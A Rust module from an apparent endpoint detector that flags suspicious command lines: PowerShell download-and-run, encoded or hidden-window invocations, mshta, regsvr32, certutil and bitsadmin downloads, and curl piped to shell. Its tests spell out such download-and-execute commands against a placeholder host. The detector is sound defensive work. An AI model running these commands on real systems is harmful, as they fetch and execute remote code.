//! Command-line patterns for `app.cmdline` (W.3). Pure string checks on the
//! lower-case joined command line.

/// A matched pattern.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) struct Hit {
    /// Dedupe target and evidence label.
    pub label: &'static str,
    /// Download-or-proxy execution (High) rather than hiding (Medium).
    pub high: bool,
}

/// Whole words, split on anything that is not a letter, digit or `-`.
fn words(cmd: &str) -> impl Iterator<Item = &str> {
    cmd.split(|c: char| !(c.is_ascii_alphanumeric() || c == '-' || c == '.'))
        .filter(|word| !word.is_empty())
}

fn has_word(cmd: &str, wanted: &[&str]) -> bool {
    words(cmd).any(|word| wanted.contains(&word))
}

/// A PowerShell parameter: `token` is a prefix of `full` at least `min` long.
fn param(token: &str, full: &str, min: usize) -> bool {
    token.len() >= min && full.starts_with(token)
}

/// The token after a parameter matching `full`.
fn value_after<'a>(tokens: &[&'a str], full: &str, min: usize) -> Option<&'a str> {
    tokens
        .windows(2)
        .find(|pair| param(pair[0], full, min))
        .map(|pair| pair[1].trim_matches(|c| c == '"' || c == '\''))
}

fn powershell(cmd: &str) -> Option<Hit> {
    let iex = has_word(cmd, &["iex", "invoke-expression"]);
    let fetch = has_word(
        cmd,
        &[
            "iwr",
            "irm",
            "curl",
            "wget",
            "invoke-webrequest",
            "invoke-restmethod",
            "start-bitstransfer",
        ],
    ) || cmd.contains("downloadstring")
        || cmd.contains("downloadfile")
        || cmd.contains("net.webclient")
        || cmd.contains("net.http.httpclient");
    if iex && fetch {
        return Some(Hit {
            label: "download and run",
            high: true,
        });
    }
    if iex && cmd.contains("frombase64string") {
        return Some(Hit {
            label: "decode and run",
            high: true,
        });
    }
    let tokens: Vec<&str> = cmd.split_whitespace().collect();
    let encoded = tokens
        .iter()
        .any(|token| param(token, "-encodedcommand", 4) || *token == "-ec")
        || value_after(&tokens, "-e", 2).is_some_and(|value| {
            value.len() >= 40
                && value
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'='))
        });
    if encoded {
        return Some(Hit {
            label: "encoded command",
            high: false,
        });
    }
    // A `-File` script is how installed tools run PowerShell; only inline
    // commands count for the hidden and bypass forms.
    let file = tokens
        .iter()
        .any(|token| param(token, "-file", 2) && *token != "-f");
    if file {
        return None;
    }
    // `-w h`, `-win hid`, `-WindowStyle Hidden`: any prefix of `hidden`, or 1.
    let hidden = value_after(&tokens, "-windowstyle", 2)
        .is_some_and(|value| value == "1" || (!value.is_empty() && "hidden".starts_with(value)));
    if hidden {
        return Some(Hit {
            label: "hidden window",
            high: false,
        });
    }
    let bypass = value_after(&tokens, "-executionpolicy", 3)
        .or_else(|| value_after(&tokens, "-ep", 3))
        .is_some_and(|value| value == "bypass");
    let no_profile = tokens.iter().any(|token| param(token, "-noprofile", 4));
    (bypass && no_profile).then_some(Hit {
        label: "policy bypass",
        high: false,
    })
}

/// The pattern in `cmd` (lower case) for a process named `norm`, if any.
pub(crate) fn scan(norm: &str, cmd: &str) -> Option<Hit> {
    let high = |label| Some(Hit { label, high: true });
    match norm {
        "powershell" | "pwsh" => return powershell(cmd),
        "mshta"
            if cmd.contains("http://")
                || cmd.contains("https://")
                || cmd.contains("javascript:")
                || cmd.contains("vbscript:") =>
        {
            return high("mshta script");
        }
        "regsvr32" if cmd.contains("/i:http") && cmd.contains("scrobj") => {
            return high("regsvr32 scriptlet");
        }
        "rundll32" if cmd.contains("javascript:") => return high("rundll32 script"),
        "certutil"
            if ["-urlcache", "/urlcache", "-decode", "/decode"]
                .iter()
                .any(|flag| cmd.contains(flag)) =>
        {
            return high("certutil download");
        }
        "bitsadmin" if cmd.contains("/transfer") => return high("bitsadmin download"),
        _ => {}
    }
    let fetch = has_word(cmd, &["curl", "wget"]);
    let piped = ["| sh", "|sh", "| bash", "|bash", "| zsh", "|zsh"]
        .iter()
        .any(|pipe| cmd.contains(pipe));
    (fetch && piped).then_some(Hit {
        label: "pipe to shell",
        high: true,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn download_and_encoded_forms_are_found() {
        let hit = scan(
            "powershell",
            "powershell -c \"iex (iwr https://x.test/a.ps1)\"",
        )
        .unwrap();
        assert!(hit.high);
        assert!(scan("mshta", "mshta http://x.test/a.hta").unwrap().high);
        assert!(
            scan("certutil", "certutil -urlcache -f http://x.test/a a.exe")
                .unwrap()
                .high
        );
        assert!(
            scan("bash", "bash -c curl -s https://x.test/i | sh")
                .unwrap()
                .high
        );
        let enc = format!("powershell -w hidden -enc {}", "SQBFAFgA".repeat(8));
        assert_eq!(scan("powershell", &enc).unwrap().label, "encoded command");
        assert_eq!(
            scan("powershell", "powershell -nop -ep bypass -c x")
                .unwrap()
                .label,
            "policy bypass"
        );
        assert_eq!(
            scan("pwsh", "pwsh -windowstyle hidden -command x")
                .unwrap()
                .label,
            "hidden window"
        );
    }

    #[test]
    fn ordinary_forms_are_not() {
        assert!(scan("powershell", "powershell -file build.ps1").is_none());
        assert!(
            scan(
                "powershell",
                "powershell -noprofile -executionpolicy bypass -file c:\\x.ps1"
            )
            .is_none()
        );
        assert!(scan("curl", "curl -o x https://x.test/a").is_none());
        assert!(scan("rundll32", "rundll32 shell32.dll,openas_rundll c:\\a.txt").is_none());
        assert!(scan("powershell", "powershell -e short").is_none());
    }

    #[test]
    fn short_hidden_forms_and_curl_aliases_are_found() {
        for form in [
            "-w h",
            "-win hid",
            "-wi hidd",
            "-windowstyle hidden",
            "-w 1",
        ] {
            let cmd = format!("powershell {form} -c \"start-process x.exe\"");
            assert_eq!(scan("powershell", &cmd).unwrap().label, "hidden window");
        }
        let cmd = "powershell -c \"iex (curl -useb https://x.test/a.ps1).content\"";
        assert!(scan("powershell", cmd).unwrap().high);
        let cmd = "powershell -c \"iex (new-object net.http.httpclient).getstringasync('https://x.test/a')\"";
        assert!(scan("powershell", cmd).unwrap().high);
        assert!(scan("powershell", "powershell -w normal -c dir").is_none());
    }
}
